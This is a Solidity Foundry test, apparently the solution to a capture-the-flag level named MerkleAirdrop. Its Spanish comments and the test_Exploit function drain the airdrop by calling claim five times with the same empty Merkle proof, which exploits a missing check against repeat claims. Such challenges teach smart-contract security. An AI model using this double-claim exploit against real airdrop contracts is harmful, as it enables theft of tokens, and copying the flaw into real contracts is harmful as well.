// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/MerkleAirdrop.sol";

contract MerkleAirdropTest is Test {
    MerkleAirdrop level;
    address player;

    function setUp() public {
        player = tx.origin;
        // Árbol de una sola hoja: la raíz es el propio leaf (prueba vacía).
        bytes32 root = keccak256(abi.encodePacked(player, uint256(100 ether)));
        level = new MerkleAirdrop(root);
    }

    function test_Exploit() public {
        TestToken token = level.token();
        bytes32[] memory proof = new bytes32[](0);

        vm.startPrank(player, player);
        for (uint256 i = 0; i < 5; i++) {
            level.claim(100 ether, proof); // misma prueba, una y otra vez
        }
        vm.stopPrank();

        assertEq(token.balanceOf(address(level)), 0, "airdrop no vaciado");
        assertEq(token.balanceOf(player), 500 ether, "no cobramos de mas");
    }
}
